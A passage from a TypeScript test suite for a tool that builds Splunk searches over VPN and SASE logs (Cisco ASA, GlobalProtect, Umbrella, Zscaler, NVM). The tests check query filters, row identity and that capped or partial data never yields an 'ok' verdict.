        gateway: "zoom-edge.corp.internal",
        defaultTunnel: "nvm-flow",
        realTunnel: "utun3",
        expectedGwFields: [
          "gateway",
          "dh",
          "dest_hostname",
          "dest_ip",
          "da",
          "host",
        ],
        expectedTunFields: [
          "tunnel",
          "iid",
          "src_interface",
          "ds",
          "flow_dns_suffix",
        ],
      },
    ];

    for (const c of cases) {
      const urlDefault = buildRemoteSaseRawEventsUrl({
        index: "sase_vpn",
        sourceKind: c.kind,
        sourcetypes: [c.sourcetype],
        gateway: c.gateway,
        tunnel: c.defaultTunnel,
        earliest: EARLIEST,
        latest: LATEST,
      });
      const qDefault =
        new URL(urlDefault, "https://splunk.local").searchParams.get("q") ?? "";
      for (const gf of c.expectedGwFields) {
        expect(qDefault).toContain(`${gf}="${c.gateway}"`);
      }
      expect(qDefault).not.toContain(`"${c.defaultTunnel}"`);

      const urlReal = buildRemoteSaseRawEventsUrl({
        index: "sase_vpn",
        sourceKind: c.kind,
        sourcetypes: [c.sourcetype],
        gateway: c.gateway,
        tunnel: c.realTunnel,
        earliest: EARLIEST,
        latest: LATEST,
      });
      const qReal =
        new URL(urlReal, "https://splunk.local").searchParams.get("q") ?? "";
      for (const tf of c.expectedTunFields) {
        expect(qReal).toContain(`${tf}="${c.realTunnel}"`);
      }
    }
  });

  it("Low: bounds ASA search with search-time message-ID terms and mnemonic gate before head, gates raw URL and GP subtype, and appends unqualified note on explicit OK verdicts", async () => {
    const asaSpl = buildRemoteSaseAsaVpnSearch({
      index: "sase_vpn",
      maxRows: 256,
    });
    const rexIdx = asaSpl.indexOf("| rex ");
    const idTermIdx = asaSpl.indexOf('"113019"');
    const whereInIdx = asaSpl.indexOf(
      "where isnotnull(mnemonics) AND mnemonics IN",
    );
    const headIdx = asaSpl.indexOf("| head ");
    expect(idTermIdx).toBeGreaterThan(0);
    expect(idTermIdx).toBeLessThan(rexIdx);
    expect(whereInIdx).toBeGreaterThan(rexIdx);
    expect(whereInIdx).toBeLessThan(headIdx);

    const asaExpandSpl = buildRemoteSaseRowExpansionSearch({
      index: "sase_vpn",
      sourceKind: "asa_vpn",
      gateway: "asa-vpn-gw01.corp.local",
      tunnel: "198.51.100.10",
      includeRowExpansion: true,
    });
    const expandWhereIdx = asaExpandSpl.indexOf(
      "where isnotnull(mnemonics) AND mnemonics IN",
    );
    const expandHeadIdx = asaExpandSpl.indexOf("| head ");
    expect(expandWhereIdx).toBeGreaterThan(0);
    expect(expandWhereIdx).toBeLessThan(expandHeadIdx);

    const asaRawUrl = buildRemoteSaseRawEventsUrl({
      index: "sase_vpn",
      sourceKind: "asa_vpn",
      sourcetypes: ["cisco:asa"],
      gateway: "asa-vpn-gw01.corp.local",
      tunnel: "198.51.100.10",
      earliest: EARLIEST,
      latest: LATEST,
    });
    const asaRawQ =
      new URL(asaRawUrl, "https://splunk.local").searchParams.get("q") ?? "";
    expect(asaRawQ).toContain('"602303"');
    expect(asaRawQ).toContain("where isnotnull(mnemonics) AND mnemonics IN");

    const gpRawUrl = buildRemoteSaseRawEventsUrl({
      index: "sase_vpn",
      sourceKind: "globalprotect",
      sourcetypes: ["pan:system"],
      gateway: "gp-portal-01",
      tunnel: "gp-ipsec",
      earliest: EARLIEST,
      latest: LATEST,
    });
    const gpRawQ =
      new URL(gpRawUrl, "https://splunk.local").searchParams.get("q") ?? "";
    expect(gpRawQ).toContain('subtype="vpn"');
    expect(gpRawQ).toContain('sourcetype="pan:globalprotect"');

    const search = vi.fn().mockResolvedValue({
      rows: [
        {
          _time: EARLIEST + 60,
          sourcetype: "pan:globalprotect",
          portal: "gp-portal-01",
          tunnel: "gp-ipsec",
          action: "gateway-connected",
          status: "ok",
        },
      ],
      warnings: [],
      errors: [],
    });
    const res = await investigateRemoteSase(
      { search },
      makeRequest(),
      {
        profiles: [makeProfile({ extra: { sourceKind: "globalprotect" } })],
        fingerprint: "fp-gp-ok",
      },
      new AbortController().signal,
      { skipConfigRecheck: true },
    );
    expect(res.verdictStatus).toBe("unknown");
    expect(res.verdict.toLowerCase()).toContain("unqualified");
  });

  it("never returns OK verdict when rows exist and another source is blocked or unavailable", async () => {
    const search = vi
      .fn()
      .mockImplementation(async (params: { search: string }) => {
        if (params.search.includes("zscaler")) {
          throw new SearchAccessDeniedError();
        }
        return {
          rows: [
            {
              _time: EARLIEST + 60,
              sourcetype: "cisco:secure:access",
              gateway: "sjc1-ztna-gw01",
              tunnel: "ztna-tunnel-02",
              action: "Allowed",
              status: "ok",
              reason: "Allowed",
            },
          ],
          warnings: [],
          errors: [],
        };
      });

    const config: ProtocolConfiguration = {
      profiles: [
        makeProfile({ id: "rs-umb", extra: { sourceKind: "umbrella" } }),
        makeProfile({
          id: "rs-zs",
          index: "zs_denied",
          extra: { sourceKind: "zscaler" },
        }),
      ],
      fingerprint: "fp-rs-partial-blocked",
    };

    const res = await investigateRemoteSase(
      { search },
      makeRequest(),
      config,
      new AbortController().signal,
      { skipConfigRecheck: true },
    );
    expect(res.rows.length).toBeGreaterThan(0);
    expect(res.verdictStatus).not.toBe("ok");
    expect(res.verdictStatus).toBe("attention");
    expect(res.bannerState).toBe("partial");

    const summary = await summarizeRemoteSase(
      { search },
      makeRequest(),
      config,
      new AbortController().signal,
      { skipConfigRecheck: true },
    );
    expect(summary.status).not.toBe("ok");
  });
});

describe("reviewer fixes: drill-in filters, untruncated reason classification, GP duration units, capped KPIs", () => {
  it("propagates summary src/dst/port filters into buildRemoteSaseRawEventsUrl", () => {
    const rawUrl = buildRemoteSaseRawEventsUrl({
      index: "nvm_idx",
      sourceKind: "nvm",
      sourcetypes: ["cisco:nvm:flowdata:v2"],
      gateway: "api.example.net",
      tunnel: "en0",
      filter: {
        src: "10.90.1.5",
        dst: "198.51.100.40",
        port: "443",
        bidirectional: false,
      },
      earliest: EARLIEST,
      latest: LATEST,
    });
    const q = decodeURIComponent(rawUrl.split("?q=")[1].split("&")[0]);
    expect(q).toContain('sa="10.90.1.5"');
    expect(q).toContain('da="198.51.100.40"');
    expect(q).toContain('sp="443"');
    expect(q).toContain('dp="443"');
  });

  it("classifies outcome from untruncated scrubbed reason (>48 chars) and treats GlobalProtect duration as seconds", () => {
    const longReasonEv = normalizeRemoteSaseRow(
      {
        _time: EARLIEST + 100,
        sourcetype: "cisco:asa",
        host: "asa-gw-01",
        mnemonics: "722023",
        reason:
          "Remote peer teardown triggered after prolonged keepalive timeout and Lost Carrier",
      },
      "asa_vpn",
    )!;
    expect(longReasonEv.reason.length).toBeLessThanOrEqual(48);
    expect(longReasonEv.outcomeCategory).toBe("flap");

    const gpEv = normalizeRemoteSaseRow(
      {
        _time: EARLIEST + 120,
        sourcetype: "pan:globalprotect",
        portal: "gp-portal-01",
        tunnel: "gp-ipsec",
        action: "gateway-connected",
        status: "ok",
        duration: 310,
      },
      "globalprotect",
    )!;
    expect(gpEv.sessionDurationSec).toBe(310);
    expect(gpEv.latencyMs).toBeUndefined();

    const gpSpl = buildRemoteSaseGlobalProtectSearch({
      index: "sase_vpn",
      maxRows: 256,
    });
    expect(gpSpl).not.toContain("duration=coalesce(duration, latency_ms");
  });

  it("labels capped KPI counts with lower-bound prefix and avoids ok status on capped counts", () => {
    const thresholds = resolveRemoteSaseThresholds();
    const okEv = normalizeRemoteSaseRow(
      {
        _time: EARLIEST + 60,
        sourcetype: "cisco:secure:access",
        gateway: "sjc1-ztna-gw01",
        tunnel: "ztna-tunnel-02",
        action: "Allowed",
        status: "ok",
        reason: "Allowed",
      },
      "umbrella",
    )!;

    const analysis = buildRemoteSaseAnalysis({
      events: [{ event: okEv, indexName: "sase_vpn" }],
      thresholds,
      earliest: EARLIEST,
      latest: LATEST,
      outcomes: [
        {
          source: "protocol_remote_sase",
          profile: "rs-umb",
          state: "partial",
          capped: true,
        },
      ],
      capped: true,
    });
    const blockedKpi = analysis.kpis.find((k) => k.id === "blocked-sessions")!;
    expect(blockedKpi.value).toBe("≥ 0");
    expect(blockedKpi.status).toBe("unknown");
    expect(blockedKpi.hint).toContain("lower bound");
    expect(analysis.verdictStatus).not.toBe("ok");
  });

  it("never shows ok status on unqualified-only or capped/partial rows, KPIs, matrix cells, or coverage", () => {
    const thresholds = resolveRemoteSaseThresholds();
    const umbrellaOkEv = normalizeRemoteSaseRow(
      {
        _time: EARLIEST + 60,
        sourcetype: "cisco:secure:access",
        gateway: "sjc1-ztna-gw01",
        tunnel: "ztna-tunnel-02",
        action: "Allowed",
        status: "ok",
        reason: "Allowed",
      },
      "umbrella",
    )!;

    const unqualifiedOnly = buildRemoteSaseAnalysis({
      events: [{ event: umbrellaOkEv, indexName: "sase_vpn" }],
      thresholds,
      earliest: EARLIEST,
      latest: LATEST,
      outcomes: [
        {
          source: "protocol_remote_sase",
          profile: "rs-umb",
          state: "complete",
        },
      ],
      capped: false,
    });
    expect(unqualifiedOnly.verdictStatus).toBe("unknown");
    expect(unqualifiedOnly.coverageStatus).toBe("unknown");
    expect(unqualifiedOnly.rows[0].status).toBe("unknown");
    expect(unqualifiedOnly.matrixCells[0].status).toBe("unknown");
    for (const kpi of unqualifiedOnly.kpis) {
      expect(kpi.status).not.toBe("ok");
    }
    expect(
      unqualifiedOnly.kpis.find((k) => k.id === "blocked-sessions")?.status,
    ).toBe("unknown");
    expect(unqualifiedOnly.kpis.find((k) => k.id === "vpn-flaps")?.status).toBe(
      "unknown",
    );
    expect(
      unqualifiedOnly.kpis.find((k) => k.id === "gateways-loss")?.status,
    ).toBe("unknown");

    const qualifiedNvmOkEv = normalizeRemoteSaseRow(
      {
        _time: EARLIEST + 60,
        sourcetype: "cisco:nvm:flowdata:v2",
        destination_hostname: "api.example.net",
        if: "en0",
        status: "ok",
      },
      "nvm",
    )!;
    const cappedNvm = buildRemoteSaseAnalysis({
      events: [{ event: qualifiedNvmOkEv, indexName: "nvm_idx" }],
      thresholds,
      earliest: EARLIEST,
      latest: LATEST,
      outcomes: [
        {
          source: "protocol_remote_sase",
          profile: "rs-nvm",
          state: "partial",
          capped: true,
        },
      ],
      capped: true,
    });
    expect(cappedNvm.verdictStatus).not.toBe("ok");
    expect(cappedNvm.rows[0].status).not.toBe("ok");
    expect(cappedNvm.matrixCells[0].status).not.toBe("ok");
    for (const kpi of cappedNvm.kpis) {
      expect(kpi.status).not.toBe("ok");
    }
    const nvmKpi = cappedNvm.kpis.find((k) => k.id === "nvm-flows")!;
    expect(nvmKpi.status).toBe("unknown");
    expect(nvmKpi.value.startsWith("≥ ")).toBe(true);
    expect(nvmKpi.hint).toContain("lower bound");

    const healthyAsaEv = normalizeRemoteSaseRow(
      {
        _time: EARLIEST + 60,
        sourcetype: "cisco:asa",
        host: "asa-gw-01",
        mnemonics: "722022",
        action: "connected",
        status: "ok",
      },
      "asa_vpn",
    )!;
    const cappedAsa = buildRemoteSaseAnalysis({
      events: [{ event: healthyAsaEv, indexName: "sase_vpn" }],
      thresholds,
      earliest: EARLIEST,
      latest: LATEST,
      outcomes: [
        {
          source: "protocol_remote_sase",
          profile: "rs-asa",
          state: "partial",
          capped: true,
        },
      ],
      capped: true,
    });
    expect(cappedAsa.verdictStatus).toBe("attention");
    expect(cappedAsa.rows[0].status).toBe("unknown");
    expect(cappedAsa.matrixCells[0].status).toBe("unknown");
    for (const kpi of cappedAsa.kpis) {
      expect(kpi.status).not.toBe("ok");
      if (kpi.status !== "not_covered") {
        expect(kpi.status).toBe("unknown");
        expect(kpi.value.startsWith("≥ ")).toBe(true);
        expect(kpi.hint).toContain("lower bound");
      }
    }
  });

  it("includes indexName in row IDs so profiles on different indexes do not merge", () => {
    const thresholds = resolveRemoteSaseThresholds();
    const ev = normalizeRemoteSaseRow(
      {
        _time: EARLIEST + 60,
        sourcetype: "cisco:nvm:flowdata:v2",
        destination_hostname: "api.example.net",
        if: "en0",
        status: "ok",
      },
      "nvm",
    )!;
    const analysis = buildRemoteSaseAnalysis({
      events: [
        { event: ev, indexName: "nvm_east" },
        { event: ev, indexName: "nvm_west" },
      ],
      thresholds,
      earliest: EARLIEST,
      latest: LATEST,
      outcomes: [
        {
          source: "protocol_remote_sase",
          profile: "p-east",
          state: "complete",
        },
        {
          source: "protocol_remote_sase",
          profile: "p-west",
          state: "complete",
        },
      ],
      capped: false,
    });
    expect(analysis.rows).toHaveLength(2);
    expect(analysis.rows[0].id).not.toBe(analysis.rows[1].id);
    expect(analysis.rows.map((r) => r.indexName).sort()).toEqual([
      "nvm_east",
      "nvm_west",
    ]);
  });

  it("scopes row identity expansion SPL to active src/dst/port filters and row action/reason", async () => {
    const expandSpl = buildRemoteSaseRowExpansionSearch({
      index: "sase_vpn",
      sourceKind: "umbrella",
      gateway: "sjc1-ztna-gw01",
      tunnel: "ztna-tunnel-02",
      includeRowExpansion: true,
      filter: {
        src: "10.90.1.5",
        dst: "198.51.100.40",
        port: "443",
        bidirectional: false,
      },
      action: "Blocked",
      reason: "Policy violation (rapid reconnect)",
    });
    const headIdx = expandSpl.indexOf("| head ");
    expect(headIdx).toBeGreaterThan(0);
    const beforeHead = expandSpl.slice(0, headIdx);
    expect(beforeHead).toContain('src_ip="10.90.1.5"');
    expect(beforeHead).toContain('dest_ip="198.51.100.40"');
    expect(beforeHead).toContain('dest_port="443"');
    expect(beforeHead).toContain('action="Blocked"');
    expect(beforeHead).toContain('reason="Policy violation"');

    const truncatedExpandSpl = buildRemoteSaseRowExpansionSearch({
      index: "sase_vpn",
      sourceKind: "asa_vpn",
      gateway: "asa-gw-01",
      tunnel: "198.51.100.10",
      includeRowExpansion: true,
      action: "terminated",
      reason: "Remote peer teardown triggered after prolon...",
    });
    expect(truncatedExpandSpl).toContain(
      'substr(reason, 1, 43)="Remote peer teardown triggered after prolon"',
    );

    const search = vi.fn().mockResolvedValue({
      rows: [],
      warnings: [],
      errors: [],
    });
    const row = makeRemoteSaseRowStub({
      sourceKind: "nvm",
      gateway: "api.example.net",
      tunnel: "en0",
      indexName: "nvm_idx",
      action: "flow",
      reason: "NVM flow",
    });
    await fetchRemoteSaseRowExpansion(
      { search },
      {
        profile: makeProfile({
          index: "nvm_idx",
          extra: { sourceKind: "nvm" },
        }),
        row,
        filter: { src: "10.90.1.5", port: "443", bidirectional: false },
        earliest: EARLIEST,
        latest: LATEST,
        signal: new AbortController().signal,
      },
    );
    const calledSearch = search.mock.calls[0][0].search as string;
    expect(calledSearch).toContain('sa="10.90.1.5"');
    expect(calledSearch).toContain('sp="443"');
    expect(calledSearch).toContain('action="flow"');
    expect(calledSearch).toContain('reason="NVM flow"');
  });
});

function makeRemoteSaseRowStub(overrides: {
  sourceKind: "umbrella" | "zscaler" | "asa_vpn" | "globalprotect" | "nvm";
  gateway: string;
  tunnel: string;
  indexName: string;
  action: string;
  reason: string;
}) {
  return {
    id: `${overrides.sourceKind}__${overrides.indexName}__${overrides.gateway}__${overrides.tunnel}`,
    sourceKind: overrides.sourceKind,
    sourceLabel: overrides.sourceKind,
    unqualified: false,
    gateway: overrides.gateway,
    tunnel: overrides.tunnel,
    action: overrides.action,
    reason: overrides.reason,
    outcomeCategory: "ok" as const,
    status: "ok" as const,
    eventCount: 1,
    sourcetypes: ["cisco:nvm:flowdata:v2"],
    indexName: overrides.indexName,
    nativeDetails: [],
  };
}
